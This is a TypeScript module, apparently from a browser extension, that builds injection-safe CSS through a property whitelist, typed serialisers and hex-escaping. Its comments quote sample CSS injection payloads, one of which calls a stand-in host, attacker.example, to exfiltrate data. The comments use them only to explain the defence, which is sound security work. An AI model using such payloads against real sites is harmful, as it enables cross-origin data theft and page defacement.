// SPDX-License-Identifier: GPL-3.0-or-later
// Injection-safe CSS generation (M4-1) — design doc §7.1, "CSS injection is
// the product's one real vulnerability class".
//
// Every string this module is handed is attacker-controlled by assumption. A
// family name is read off a page the user visited (that page authors its own
// `font-family` strings, and `getComputedStyle` hands them back verbatim),
// survives a JSON round-trip through extension storage, and is then written
// into a stylesheet injected into a DIFFERENT origin. A name carrying
//
//     "; } * { background: url(https://attacker.example/?c=) } .x {
//
// escapes its rule and lands as author CSS on a site the attacker does not
// control — request forgery, layout spoofing, and exfiltration of anything
// expressible through a selector. That is a cross-origin escalation, and it
// is the one this file exists to make impossible.
//
// Pure. No DOM, no globals, no `chrome.*` — the same core boundary the rest
// of the package keeps (see capture/sample.ts's header), which is also what
// makes this testable against a CSS parser without shipping one.
//
// ---------------------------------------------------------------------------
// The shape of the defence, and why it is shaped this way
// ---------------------------------------------------------------------------
//
// Three gates, in series. Each is independently sufficient for a different
// class of mistake, which is the point of having three:
//
//   1. THE PROPERTY WHITELIST. A property that is not one of the eight in
//      {@link WHITELISTED_PROPERTIES} is dropped. Membership is a `Set`
//      built from the same frozen tuple the `WhitelistedProperty` union is
//      derived from, so the runtime check and the type cannot drift apart —
//      the pattern fonts/encode.ts's `FONT_MIME_TYPES` established. The
//      emitted property text is therefore one of eight literals, never an
//      input string: `Set.prototype.has` is exact (SameValueZero) string
//      equality, so a value that passes IS those code points.
//   2. A TYPED SERIALISER PER PROPERTY. Each takes `unknown` and returns
//      either a CSS value string it built itself, or `null` to drop the
//      declaration. No serialiser passes its input through as text. Family
//      names become quoted CSS strings over a closed alphabet
//      ({@link quoteCssString}); every numeric is range-checked and
//      re-serialised from the number, never from the caller's text.
//   3. A STRUCTURAL GATE ON THE ASSEMBLED VALUE. Whatever a serialiser
//      returns must match {@link SAFE_DECLARATION_VALUE} before it is
//      emitted. This gate is redundant with gate 2 by construction and is
//      here anyway, because "redundant with a correct implementation" is the
//      same sentence as "the only thing standing between a serialiser bug
//      and a cross-origin escalation". A serialiser regression drops a
//      declaration instead of injecting one.
//
// "Never interpolate untrusted values" (design doc §7.1) is honoured for
// VALUES in the strong sense: the only strings that reach a template literal
// are (a) the eight property literals, (b) serialiser output that has passed
// gate 3, (c) this file's own scaffolding, and (d) THE SELECTOR.
//
// (d) is the weak one, and it is named rather than buried. A selector is
// caller-supplied text that passes only `isSafeSelector` — a containment
// check, not a serialiser: it is emitted as given, not rebuilt from a closed
// alphabet the way a value is. What that buys is bounded and worth stating
// exactly: a selector cannot carry `{`, `}`, `;`, `"`, `'`, `\`, `@`, `<`, `>`
// or `[`, and its parentheses must balance, so it can neither terminate the
// rule it heads nor open a block that outlives it. What it does NOT buy is
// that the selector is well-formed or targets what the caller meant.
//
// An earlier version of this comment claimed there was no (d) — "nothing else
// is ever concatenated". The gap between that claim and the code is exactly
// where review found the unbalanced-paren defect (see `isSafeSelector`). The
// lesson, and the reason this paragraph is this long: a comment that asserts a
// property the code does not have is worse than no comment, because the next
// reader stops looking.
//
// ---------------------------------------------------------------------------
// Escaping: an allowlist, not an escape list — and WHY, concretely
// ---------------------------------------------------------------------------
//
// The obvious reading of the brief — "family names emitted as quoted CSS
// strings with `"` and `\` escaped" — is to emit `\"` and `\\` and stop.
// That is CORRECT CSS, and it is not what this file does. The reason is the
// lesson fonts/google.ts paid for: TWO PARSERS THAT DISAGREE ABOUT WHERE A
// TOKEN ENDS ARE A VULNERABILITY, even when one of them is right. Its first
// version handed raw CSS tokens to `new URL()`; the URL parser read `\` as a
// path separator and the CSS tokenizer read it as an escape, so a check that
// passed validated a host the browser would never fetch.
//
// A `\`-escaped CSS string has exactly that property. Whether the string ends
// at a given `"` depends on counting preceding backslashes — a rule a
// conformant tokenizer implements and a naive scanner does not. The naive
// scanners are real and this project's output passes through several of them:
// happy-dom's CSS parser (this package's own test environment — it splits
// `"\"; } * { … }"` into three rules where Chromium reads one string; measured,
// see stylesheet.test.ts), whatever a devtools panel, a CSP report pipeline,
// a log scrubber, or a future maintainer's regex does with the persisted CSS
// string M4-5 keeps in session storage.
//
// So the alphabet inside an emitted string is closed instead:
//
//     A-Z  a-z  0-9  SPACE  .  _  +  -
//
// and EVERY other code point — without exception, without a blacklist to keep
// current — is emitted as a CSS hex escape. `"` and `\` are not special-cased;
// they simply are not in the set. The consequence is the property that makes
// the three gates above provable rather than argued:
//
//     THE EMITTED CSS CONTAINS NO `"` OR `\` INSIDE ANY STRING AT ALL.
//
// Every parser — conformant, naive, regex, or not yet written — therefore
// agrees about where each string ends, because the only `"` characters in the
// output are the two this file wrote. There is nothing left to disagree about.
//
// What that buys, itemised against the hazards worth naming:
//
//   - `"` and `\`: hex-escaped, so no quote-counting anywhere. Covered.
//   - RAW NEWLINES (LF/CR/FF). A raw newline in a CSS string is a parse
//     error: the tokenizer emits a <bad-string>, abandons the string, and
//     resumes in normal mode — so a following `}` closes the rule and the
//     attacker is out. Confirmed in Chromium: `font-family: "Int⏎er; } * {
//     background: url(x) } .y {"` parses to THREE rules. Hex-escaped here, so
//     unreachable.
//   - U+2028 / U+2029. NOT CSS newlines (CSS newlines are LF, CR, FF only —
//     confirmed: Chromium keeps them inside the string), so they are not a
//     CSS hazard. They are JS line terminators, which matters the moment this
//     CSS string is embedded in a generated script or a JSON-ish log. Escaped
//     for free by the allowlist; no special case needed.
//   - `</style>`. This output goes to the extension's `scripting.insertCSS`
//     call (SPEC §6.5), which never touches an HTML parser, so an HTML-context
//     escape is not reachable TODAY, and NOTHING IN THE SHIPPED EXTENSION PUTS
//     THIS TEXT IN A `<style>` ELEMENT. (An earlier version of this comment
//     said "M4-5 already introduces a shadow host, which is exactly where
//     someone would". That was false in both halves: M4-5 is revert, which adds
//     no DOM at all, and the shadow host is the revert pill — M5-2, still
//     unbuilt. Corrected in M4-5 rather than left as a forward reference to
//     work that does not exist.) It becomes reachable the day the pill lands
//     and renders any of this text inside its root. `<` and `>` are outside the
//     alphabet, so `</style>` cannot survive, and that safety costs nothing
//     and needs no one to remember it.
//   - C0/C1 CONTROLS, DEL, U+0000. Escaped. (A `\0` escape resolves to U+FFFD
//     per CSS Syntax §4.3.7, so a NUL cannot smuggle a NUL either.)
//   - LONE SURROGATES. `for…of` yields one per unpaired code unit;
//     `codePointAt` gives 0xD800-0xDFFF and the escape is emitted. CSS maps a
//     surrogate escape to U+FFFD (verified in Chromium: `"\d800 x"` → `"�x"`),
//     so the NAME is mangled — it will match no installed font — but it
//     cannot escape the string, which is the property that matters. Dropping
//     the value outright was considered; escaping keeps the serialiser total
//     and the failure visible as a font that does not resolve rather than a
//     declaration that silently vanishes.
//
// What it deliberately does NOT do, stated plainly:
//
//   - It does not preserve non-ASCII family names legibly. 「ヒラギノ角ゴ」
//     is emitted as `\30d2 \30e9 …`. That is still the CORRECT name — a
//     conformant engine unescapes it and matches the font — but the CSS is
//     unreadable and ~7x longer, and it does depend on the target engine
//     implementing hex escapes (all do; it is CSS Syntax §4.3.7). The
//     alternative, passing non-ASCII through verbatim, would mean auditing
//     every future non-ASCII code point for parser-confusion potential
//     forever. This is the trade: legibility for a closed alphabet.
//   - It does not validate that a family name names a real font. Nothing can.
//   - It does not stop the target page from being restyled BY THE
//     WHITELISTED PROPERTIES. A capture can legitimately set 512px type. The
//     numeric ranges below bound that (see "Ranges are defacement guards"),
//     but a capture is allowed to look bad; it is not allowed to run CSS the
//     whitelist does not name.
//
// ---------------------------------------------------------------------------
// Ranges are defacement guards, not tidiness
// ---------------------------------------------------------------------------
//
// Each numeric serialiser bounds its input. Those bounds are part of the
// security surface, not input hygiene: `font-size: 99999px` or
// `letter-spacing: 9999em` on an unrelated origin is a defacement — every
// glyph off-screen, the page unusable — reachable with values that are
// perfectly well-formed CSS and would sail through any escaping. Bounds are
// therefore set to the widest value a real page plausibly renders and no
// wider, and a value outside them drops the declaration. Dropping costs a
// missing declaration on an exotic page; not dropping costs the target site.
//
// ---------------------------------------------------------------------------
// Numbers: what re-serialisation must guarantee
// ---------------------------------------------------------------------------
//
// "Parsed and re-serialised as numbers" has four failure modes worth naming,
// all handled by {@link formatCssNumber} plus the range checks:
//
//   - `NaN`, `Infinity`, `-Infinity`: rejected by `Number.isFinite`. `1e400`
//     is already `Infinity` by the time it is a `number`, so it is the same
//     case, and a *string* `'1e400'` never reaches a serialiser because every
//     numeric serialiser requires `typeof value === 'number'`.
//   - `-0`. Any value that rounds to zero is emitted as the literal `0`. Be
//     precise about what that guard is worth, because the obvious
//     justification is wrong: with the ROUNDING STEP in front of it,
//     `toFixed` has already normalised the sign away — `Math.round(-0.0004 *
//     1000) / 1000` is `-0`, and `(-0).toFixed(3)` is `"0.000"`, not
//     `"-0.000"` (verified). So the guard is currently redundant, and
//     deleting it is a mutation the suite does NOT catch (reported as such).
//     It is kept because it is the only place the intent is stated, and
//     because it becomes load-bearing the moment anyone formats without
//     rounding first: `(-0.0004).toFixed(3)` IS `"-0.000"`, which
//     trailing-zero trimming turns into `"-0"`.
//   - EXPONENTIAL OUTPUT. `String(1e-7)` is `"1e-7"`. Contrary to what the
//     brief assumed, that IS valid CSS — CSS Syntax §4.3.12 consumes an
//     exponent, and Chromium accepts `font-size: 1e-7px` and reports it back
//     as `1e-07px` (measured). It is avoided anyway: happy-dom's parser DROPS
//     that same declaration (measured), a length of 1e-7px is indistinguishable
//     from zero on any display, and fixed-point output keeps the persisted CSS
//     string M4-5 compares byte-for-byte stable.
//
//     BE PRECISE ABOUT WHAT PREVENTS IT, because the obvious answer is wrong.
//     It is not `toFixed`: JS only renders exponentially below 1e-6 or at or
//     above 1e21, and the RANGES below exclude both — every value that reaches
//     `formatCssNumber` has already been rounded to 3 or 4 decimals inside a
//     bound of at most 65535, so `String(rounded)` and `toFixed`+trim agree on
//     every reachable input. Review confirmed this by mutation: swapping in
//     `String(rounded)` survives the whole suite over 800,000 in-range samples.
//     So "never emits exponential text" is a consequence of the RANGE CHECKS,
//     which are tested; `toFixed` buys canonical, deterministic digits (one
//     spelling per value for M4-5's byte comparison), not exponent safety.
//   - EXPONENTIAL INPUT. `1e2` is just the number 100 by the time it arrives;
//     there is no text to pass through. That is the whole point of taking a
//     `number` and refusing a string.
//
// Units are the correctness half, and they are a property of the PROPERTY,
// never of the caller: `font-weight` and `line-height` are unitless (a bare
// `1.5` line-height is a RATIO — `line-height: 1.5px` is a different and
// nearly always wrong declaration), `font-size` is px, `letter-spacing` is em.
// Those match `TypeToken`'s documented units in types/capture.ts exactly, and
// {@link declarationsForTypeToken} is the one place the mapping is written.

import { FONT_STYLES, type FontStyle, type TypeToken } from '../types/capture.js';

// ---------------------------------------------------------------------------
// The property whitelist
// ---------------------------------------------------------------------------

/**
 * The eight properties this module may emit — design doc §7.1's list,
 * verbatim.
 *
 * A frozen tuple rather than a bare array, and the source of BOTH the
 * {@link WhitelistedProperty} union and the runtime membership set, so that
 * adding a property is one edit that fails to compile until a serialiser
 * exists for it (see {@link SERIALIZERS}) — rather than a code-review
 * question.
 *
 * The order is also the EMISSION order (see {@link buildDeclarations}), which
 * makes output deterministic regardless of the order a caller supplies
 * declarations in. None of the eight is a shorthand and none overlaps another
 * (`font` — which would — is deliberately absent), so reordering cannot change
 * what the rule means.
 */
export const WHITELISTED_PROPERTIES = Object.freeze([
  'font-family',
  'font-weight',
  'font-size',
  'line-height',
  'letter-spacing',
  'font-style',
  'font-feature-settings',
  'font-variation-settings',
] as const);

export type WhitelistedProperty = (typeof WHITELISTED_PROPERTIES)[number];

/**
 * Runtime membership, derived from the same tuple as the type above.
 *
 * The `Set` is what makes gate 1 real: `WhitelistedProperty` is erased at
 * runtime, and every value in this package is treated as untrusted at a JS
 * boundary (extension message payloads, a `Capture` read back from storage —
 * see `parseCapture`), so a `property` field arriving as `'constructor'` or
 * `'--anything'` must be rejected by code, not by a type.
 */
const WHITELIST: ReadonlySet<string> = new Set<string>(WHITELISTED_PROPERTIES);

/** Whether `property` is one of the eight properties that may be emitted. */
export function isWhitelistedProperty(property: string): property is WhitelistedProperty {
  return WHITELIST.has(property);
}

// ---------------------------------------------------------------------------
// Bounds
// ---------------------------------------------------------------------------

/**
 * Longest family name accepted, in UTF-16 code units, counted BEFORE escaping
 * (which can expand a name ~7x).
 *
 * The longest family in this repo's own Google Fonts catalogue is "Cormorant
 * Garamond" at 18 (measured over all 76 rows); the longest names that ship
 * anywhere are things like "Apple Color Emoji" and "Hiragino Kaku Gothic
 * ProN W3", still well under 40. 128 is ~3x that. A name past it is not a
 * font, it is a payload or a bug, and it is dropped rather than escaped —
 * escaping a megabyte of hostile text is safe but pointlessly expensive, and
 * the resulting stylesheet is itself a cost the target page pays.
 */
export const MAX_FAMILY_NAME_LENGTH = 128;

/**
 * Longest accepted `font-family` stack.
 *
 * The widest system font stack in common use ("-apple-system,
 * BlinkMacSystemFont, Segoe UI, Roboto, Helvetica Neue, Arial, Noto Sans,
 * sans-serif, Apple Color Emoji, Segoe UI Emoji, Segoe UI Symbol, Noto Color
 * Emoji") is twelve entries. 24 is double that. An over-long stack drops the
 * whole declaration rather than being truncated: truncation would silently
 * change which font renders, which is the kind of quiet wrongness P0-6 exists
 * to forbid.
 */
export const MAX_FONT_FAMILY_STACK = 24;

/**
 * Longest accepted `font-feature-settings` / `font-variation-settings` list.
 * A face exposes a handful of axes and a page enables a handful of features;
 * 32 is far past both.
 */
export const MAX_FONT_SETTINGS = 32;

/** Longest accepted selector, in UTF-16 code units. See {@link isSafeSelector}. */
export const MAX_SELECTOR_LENGTH = 512;

// ---------------------------------------------------------------------------
// String escaping
// ---------------------------------------------------------------------------

/**
 * The closed alphabet emitted verbatim inside a CSS string: `A-Z`, `a-z`,
 * `0-9`, space, `.`, `_`, `+`, `-`.
 *
 * Chosen to cover what real family names contain — "Helvetica Neue", "Source
 * Sans 3", "PT_Sans", "-apple-system", "Font Awesome 5 Free" — while
 * excluding every code point any tokenizer treats as structure. Note what is
 * NOT here and would be harmless inside a conformant CSS string: `'`, `&`,
 * `(`, `)`, `/`, `,`, `#`. They are excluded because "harmless in a
 * conformant CSS string" is a narrower claim than "harmless in every consumer
 * of this text", and the cost of excluding them is a longer escape sequence
 * in a family name almost nobody has.
 */
function isVerbatimInString(codePoint: number): boolean {
  return (
    (codePoint >= 0x30 && codePoint <= 0x39) || // 0-9
    (codePoint >= 0x41 && codePoint <= 0x5a) || // A-Z
    (codePoint >= 0x61 && codePoint <= 0x7a) || // a-z
    codePoint === 0x20 || // space
    codePoint === 0x2e || // .
    codePoint === 0x5f || // _
    codePoint === 0x2b || // +
    codePoint === 0x2d // -
  );
}

/**
 * Emit `value` as a double-quoted CSS string, hex-escaping everything outside
 * {@link isVerbatimInString}'s alphabet.
 *
 * ## Why every escape carries a trailing space
 *
 * CSS Syntax §4.3.7 consumes up to six hex digits AND THEN, if the next code
 * point is whitespace, consumes that too as a terminator. Both halves of that
 * rule bite, in opposite directions, and both were confirmed in Chromium:
 *
 *   - Without a terminator, the escape runs into the next character when that
 *     character is a hex digit: `"\41BC"` is not `ABC`, it is U+41BC (`䆼`).
 *   - Padding to a full six digits does NOT fix it, because the whitespace
 *     rule applies regardless of digit count: `"\000041 BC"` still eats the
 *     space and yields `ABC`, so a family name whose escaped character is
 *     followed by a real space would silently lose that space.
 *
 * So the emitted form is always `\` + 1-6 lowercase hex digits + exactly one
 * space, and a real space that follows survives as a second space
 * (`"\41  B"` → `A B`). One shape, no adjacency analysis, nothing for a
 * future edit to get subtly wrong.
 */
export function quoteCssString(value: string): string {
  let out = '"';
  for (const character of value) {
    const codePoint = character.codePointAt(0);
    // Unreachable: iterating a string yields only non-empty code-point
    // strings. It is written out because `codePointAt` is typed
    // `number | undefined` under the workspace's strictness and a non-null
    // assertion is lint-banned — the same bind fonts/encode.ts resolves with
    // a `DataView`. Escaping (rather than skipping) is the safe branch if it
    // ever did happen.
    if (codePoint === undefined) continue;
    out += isVerbatimInString(codePoint) ? character : `\\${codePoint.toString(16)} `;
  }
  return `${out}"`;
}

/**
 * The complete grammar of a value this module is willing to emit — gate 3.
 *
 * A value is a sequence of bare tokens over `[A-Za-z0-9 ,.+_-]` and quoted
 * strings whose contents are the verbatim alphabet or well-formed
 * `\<hex> ` escapes. Nothing else: no `;`, `{`, `}`, `:`, `(`, `)`, `<`, `>`,
 * `@`, `/`, `!`, `'`, `#`, `*`, and no `"` or `\` except in the exact
 * positions this grammar allows.
 *
 * This is the machine-checkable form of the invariant the file header argues
 * for, which is why it is a check and not a comment. Every alternation branch
 * starts with a distinct character class, so matching is linear — there is no
 * backtracking blowup to worry about on a hostile input.
 *
 * Exported so a test can assert it over generated output independently of any
 * CSS parser's opinion. See stylesheet.test.ts on why that matters: happy-dom
 * is not a faithful CSS parser, and an invariant that needs no parser at all
 * is the one assertion no parser bug can make vacuous.
 */
export const SAFE_DECLARATION_VALUE =
  /^(?:[A-Za-z0-9 ,.+_-]|"(?:[A-Za-z0-9 ._+-]|\\[0-9a-f]{1,6} )*")*$/;

// ---------------------------------------------------------------------------
// Numbers
// ---------------------------------------------------------------------------

/**
 * A finite `number` within `[min, max]`, or `null`.
 *
 * Only `typeof value === 'number'` is accepted — never a numeric string. That
 * is the acceptance criterion "a malformed numeric drops the declaration
 * rather than emitting raw text" taken at its strongest: there is no code path
 * on which caller-supplied TEXT can become a numeric CSS value, so
 * `'400; } * { background: url(x) } .y {'` is not parsed, salvaged, or
 * partially accepted — it is not a number, so the declaration is dropped.
 * `parseCapture` already guarantees these fields arrive as finite numbers, so
 * refusing strings costs nothing real.
 *
 * `NaN` fails `Number.isFinite`; so do `Infinity` and `-Infinity`, which is
 * also where a `1e400` literal ends up.
 */
function finiteNumberIn(value: unknown, min: number, max: number): number | null {
  if (typeof value !== 'number' || !Number.isFinite(value)) return null;
  if (value < min || value > max) return null;
  return value;
}

/**
 * Fixed-point decimal, trailing zeros trimmed, never exponential, never `-0`.
 *
 * See the file header ("Numbers") for why exponential output is avoided even
 * though Chromium accepts it. `toFixed` is exact and non-exponential for
 * every magnitude below 1e21; the callers' ranges cap magnitude at 65535.
 */
function formatCssNumber(value: number, decimals: number): string {
  const factor = 10 ** decimals;
  const rounded = Math.round(value * factor) / factor;
  // `=== 0` is true for `-0` as well: anything that rounds to zero is emitted
  // as the unsigned literal. Redundant today — `toFixed` on a `-0` already
  // yields `"0.0000"` — and kept deliberately; see the file header's
  // "Numbers" note for why, and for the fact that removing it is a surviving
  // mutation rather than a caught one.
  if (rounded === 0) return '0';
  const fixed = rounded.toFixed(decimals);
  return fixed.includes('.') ? fixed.replace(/0+$/, '').replace(/\.$/, '') : fixed;
}

// ---------------------------------------------------------------------------
// font-family
// ---------------------------------------------------------------------------

/**
 * Generic font families (CSS Fonts 4 §9.2) plus the two vendor identifiers
 * every real system stack starts with.
 *
 * These MUST be emitted as bare identifiers, not strings: `font-family:
 * "sans-serif"` does not mean the generic, it means a font family literally
 * named "sans-serif" — so quoting a stack's fallback silently deletes the
 * fallback. That is a correctness bug with no security component, and it is
 * the reason this table exists rather than "quote everything".
 *
 * Emission is still not a pass-through: the key is the caller's string folded
 * to lower case, and the VALUE — a literal in this file — is what gets
 * written. A hostile input can at most select one of these fifteen literals.
 *
 * A family genuinely named "Serif" is therefore emitted as the generic. That
 * is an accepted, deliberate loss: the generic reading is what the source page
 * almost certainly meant, and there is no way to tell the two apart from a
 * computed `font-family` string.
 */
const GENERIC_FAMILY_KEYWORDS: ReadonlyMap<string, string> = new Map([
  ['serif', 'serif'],
  ['sans-serif', 'sans-serif'],
  ['cursive', 'cursive'],
  ['fantasy', 'fantasy'],
  ['monospace', 'monospace'],
  ['system-ui', 'system-ui'],
  ['ui-serif', 'ui-serif'],
  ['ui-sans-serif', 'ui-sans-serif'],
  ['ui-monospace', 'ui-monospace'],
  ['ui-rounded', 'ui-rounded'],
  ['math', 'math'],
  ['emoji', 'emoji'],
  ['fangsong', 'fangsong'],
  // Not generics; vendor identifiers Blink and WebKit resolve specially. They
  // head virtually every real system stack, and a quoted `"-apple-system"`
  // resolves to nothing, so they belong in the bare-identifier table for the
  // same reason the generics do.
  ['-apple-system', '-apple-system'],
  ['blinkmacsystemfont', 'BlinkMacSystemFont'],
]);

/**
 * Serialise a `font-family` stack.
 *
 * Takes an ARRAY and nothing else — deliberately not `string | string[]`. A
 * bare string would invite passing a computed CSS value (`'Inter, sans-serif'`)
 * which this code cannot distinguish from a family whose name contains a
 * comma; it would be escaped safely and then match no font, i.e. fail
 * silently. A caller with one family passes `[family]`.
 *
 * Per-entry: a non-string, an empty/whitespace-only name, or one over
 * {@link MAX_FAMILY_NAME_LENGTH} is SKIPPED (a bad fallback should not cost
 * the good ones). If nothing survives, the declaration is dropped. An
 * over-long stack drops the declaration outright — see
 * {@link MAX_FONT_FAMILY_STACK}.
 */
function serializeFontFamily(value: unknown): string | null {
  if (!Array.isArray(value)) return null;
  const entries = value as readonly unknown[];
  // Indexed, not `for…of`, and review found the reason: `for…of` runs the
  // object's `Symbol.iterator`, and an array can override it
  // (`arr[Symbol.iterator] = function* () {}` — still `Array.isArray`, still
  // `length === 2`, yields nothing). So the cap was checked against `length`
  // while the loop was bounded by the iterator: an override could yield 200
  // entries past a cap of 24, or none at all past a cap it satisfied. Indexing
  // makes the bound and the checked number the same number.
  //
  // Not reachable from a JSON-parsed capture, where every array is an ordinary
  // one — but "not reachable today" is the assumption this package makes a
  // point of not relying on, and the fix costs nothing. The related hazard, a
  // `length` GETTER that answers differently on a second read, is ruled out
  // one step earlier by `Array.isArray`: a genuine array's `length` is
  // non-configurable, so it cannot be redefined at all (verified — the
  // `defineProperty` throws). `count` is still read once, so the code does not
  // depend on that fact holding.
  const count = entries.length;
  if (count === 0 || count > MAX_FONT_FAMILY_STACK) return null;

  const parts: string[] = [];
  for (let index = 0; index < count; index += 1) {
    const entry = entries[index];
    if (typeof entry !== 'string') continue;
    const trimmed = entry.trim();
    if (trimmed.length === 0 || trimmed.length > MAX_FAMILY_NAME_LENGTH) continue;
    const generic = GENERIC_FAMILY_KEYWORDS.get(trimmed.toLowerCase());
    parts.push(generic ?? quoteCssString(trimmed));
  }

  return parts.length === 0 ? null : parts.join(', ');
}

// ---------------------------------------------------------------------------
// Numeric properties
// ---------------------------------------------------------------------------

/**
 * `font-weight`, as a unitless integer in CSS Fonts 4's `[1, 1000]`.
 *
 * Rounded, because a fractional weight is meaningless to a static face and
 * merely noise on a variable one (`wght` precision belongs in
 * `font-variation-settings`). The keywords `normal`/`bold`/`lighter`/`bolder`
 * are not accepted: `TypeToken.weight` is a number by construction, and
 * accepting keywords would mean a second, string-shaped code path into a
 * numeric property for no gain.
 */
function serializeFontWeight(value: unknown): string | null {
  const weight = finiteNumberIn(value, 1, 1000);
  return weight === null ? null : String(Math.round(weight));
}

/**
 * `font-size` in px.
 *
 * Capped at 512px: the largest hero type anyone renders is ~200px, and beyond
 * this a capture is defacing the target page rather than restyling it (see
 * "Ranges are defacement guards"). Zero and negative sizes are invalid CSS and
 * are dropped rather than clamped. Three decimals is finer than any display
 * resolves and matches what `getComputedStyle` reports.
 */
function serializeFontSize(value: unknown): string | null {
  const size = finiteNumberIn(value, 0.001, 512);
  return size === null ? null : `${formatCssNumber(size, 3)}px`;
}

/**
 * `line-height` as a UNITLESS ratio — never `px`.
 *
 * The distinction is load-bearing: a unitless line-height is inherited as a
 * ratio and re-multiplied against each descendant's own font-size, which is
 * the whole reason `TypeToken.lineHeight` stores a ratio. Emitting `1.5px`
 * here would collapse every line box on the target page.
 *
 * Bounded at 10 for the same defacement reason as `font-size`; four decimals
 * because real ratios are things like 1.4285 (20/14).
 */
function serializeLineHeight(value: unknown): string | null {
  const ratio = finiteNumberIn(value, 0.001, 10);
  return ratio === null ? null : formatCssNumber(ratio, 4);
}

/**
 * `letter-spacing` in em.
 *
 * em, not px, so tracking scales with the size it was captured against —
 * `TypeToken.letterSpacing`'s documented unit. Negative values are legitimate
 * and common (tight display tracking), so the range is symmetric; ±1em is
 * roughly 10x the widest tracking real type uses, and past it the target page's
 * text is simply destroyed.
 *
 * Note `formatCssNumber`'s zero handling matters here more than anywhere else:
 * `letterSpacing` is frequently exactly 0, and a captured `-0` (a real
 * possibility once a `-0.0001` is rounded) must not emit `-0em`.
 */
function serializeLetterSpacing(value: unknown): string | null {
  const spacing = finiteNumberIn(value, -1, 1);
  return spacing === null ? null : `${formatCssNumber(spacing, 4)}em`;
}

// ---------------------------------------------------------------------------
// font-style
// ---------------------------------------------------------------------------

/**
 * The literal emitted for each {@link FontStyle}.
 *
 * A `Record` over the union rather than re-emitting the validated input, so
 * that adding a `FontStyle` variant is a compile error here — the
 * `FONT_MIME_TYPES` totality pattern, and the same reason types/capture.ts
 * exports `FONT_STYLES` at all ("a consumer outside this package must check
 * against the SAME set `parseCapture` uses"). `oblique <angle>` is not
 * modelled by `FontStyle` and so is not emitted.
 */
const FONT_STYLE_KEYWORDS: Readonly<Record<FontStyle, string>> = Object.freeze(
  Object.assign(Object.create(null) as Record<FontStyle, string>, {
    normal: 'normal',
    italic: 'italic',
  } satisfies Record<FontStyle, string>),
);

function serializeFontStyle(value: unknown): string | null {
  if (typeof value !== 'string' || !FONT_STYLES.has(value as FontStyle)) return null;
  return FONT_STYLE_KEYWORDS[value as FontStyle];
}

// ---------------------------------------------------------------------------
// font-feature-settings / font-variation-settings
// ---------------------------------------------------------------------------

/**
 * One `<tag> <value>` pair for `font-feature-settings` or
 * `font-variation-settings`.
 *
 * ## Why these two properties take a STRUCT and never a string
 *
 * They are the sharp ones in the whitelist. Their grammar is
 * `"liga" 1, "kern" 0` / `"wght" 700` — a comma-separated list of QUOTED
 * STRINGS with numbers, so a value passed through as text is a second
 * injection surface with a different grammar from a family name, and one that
 * looks safe precisely because it already contains quotes.
 *
 * Both alternatives the brief offers were considered. Dropping the properties
 * entirely is defensible — nothing in the capture pipeline produces them today
 * (`TypeToken` has no field for either) — but it would leave two names in the
 * whitelist with no serialiser behind them, and the first person to need them
 * would be writing this code under deadline. Passing a captured string through
 * a family-name escaper is not an option: the escaper hex-escapes `"`, so
 * `"liga" 1` would become the single nonsense feature tag `\22 liga\22  1`.
 *
 * So: a structured input, and no string path at all. `serializeFontFeature`
 * and `serializeFontVariation` REJECT a string outright — there is no way to
 * hand this module a raw CSS value for these properties and have it emitted.
 * A captured `font-feature-settings` text blob does not get sanitised; it gets
 * dropped, which is the correct outcome for a value nothing yet produces.
 *
 * The tag alphabet does the rest. An OpenType tag is exactly four characters;
 * restricting them to `[A-Za-z0-9]` (registered feature tags are
 * `liga`/`kern`/`ss01`/`cv11`, axis tags are `wght`/`wdth`/`opsz`/`GRAD` —
 * case is significant and preserved) means the emitted tag contains no
 * metacharacter at all, so the quotes around it cannot be closed early. The
 * tag is still routed through {@link quoteCssString} rather than concatenated
 * raw: on this alphabet the escaper is the identity function, so it costs
 * nothing, and it means loosening the alphabet later cannot silently remove
 * the escaping too.
 */
export type FontSettingPair = {
  /** Exactly four `[A-Za-z0-9]` characters. Case is significant. */
  tag: string;
  value: number;
};

const OPENTYPE_TAG = /^[A-Za-z0-9]{4}$/;

/**
 * Validate one entry as a {@link FontSettingPair}, or `null`.
 *
 * Split out so the exported type is the one the validator actually returns
 * rather than documentation nothing references — review's note that
 * `FontSettingPair` was exported and used nowhere, with `serializeSettings`
 * doing the shape check through an inline cast instead.
 */
function parseFontSettingPair(entry: unknown): FontSettingPair | null {
  if (typeof entry !== 'object' || entry === null || Array.isArray(entry)) return null;
  const { tag, value } = entry as { tag?: unknown; value?: unknown };
  if (typeof tag !== 'string' || !OPENTYPE_TAG.test(tag)) return null;
  if (typeof value !== 'number') return null;
  return { tag, value };
}

/**
 * Shared shape for both settings properties: a bounded list of
 * `{ tag, value }`, each value serialised by `formatValue`. One malformed
 * entry drops the WHOLE declaration rather than being skipped — unlike a
 * font-family stack, where a bad fallback is independent of the good ones, a
 * feature or axis list is a single intent and silently dropping one axis
 * produces a face nobody asked for.
 */
function serializeSettings(
  value: unknown,
  formatValue: (value: number) => string | null,
): string | null {
  if (!Array.isArray(value)) return null;
  const entries = value as readonly unknown[];
  // Indexed, with `length` read once — see `serializeFontFamily` for why.
  const count = entries.length;
  if (count === 0 || count > MAX_FONT_SETTINGS) return null;

  const parts: string[] = [];
  for (let index = 0; index < count; index += 1) {
    const pair = parseFontSettingPair(entries[index]);
    if (pair === null) return null;
    const formatted = formatValue(pair.value);
    if (formatted === null) return null;
    parts.push(`${quoteCssString(pair.tag)} ${formatted}`);
  }

  // Unreachable while `count > 0` and every iteration either pushes or
  // returns — and asserted anyway, because review reached it: an array whose
  // `Symbol.iterator` yielded nothing under the old `for…of` produced `''`,
  // which gate 3's grammar accepts (it matches the empty string), emitting
  // `font-feature-settings:  !important`. The indexed loop above is the real
  // fix; this is the belt.
  return parts.length === 0 ? null : parts.join(', ');
}

/**
 * `font-feature-settings`. Feature values are non-negative integers (CSS
 * Fonts 4 §6.4: an `<integer>`, where 0 is "off" and any positive value
 * selects an alternate); 65535 is the widest an OpenType feature parameter can
 * be.
 */
function serializeFontFeatureSettings(value: unknown): string | null {
  return serializeSettings(value, (setting) => {
    const parsed = finiteNumberIn(setting, 0, 65535);
    return parsed === null ? null : String(Math.round(parsed));
  });
}

/**
 * `font-variation-settings`. Axis values are real numbers — `wght 437.5` is
 * meaningful on a variable face — bounded by the OpenType `Fixed` range that
 * axis values are stored in.
 */
function serializeFontVariationSettings(value: unknown): string | null {
  return serializeSettings(value, (setting) => {
    const parsed = finiteNumberIn(setting, -32768, 32767);
    return parsed === null ? null : formatCssNumber(parsed, 4);
  });
}

// ---------------------------------------------------------------------------
// The serialiser table
// ---------------------------------------------------------------------------

type ValueSerializer = (value: unknown) => string | null;

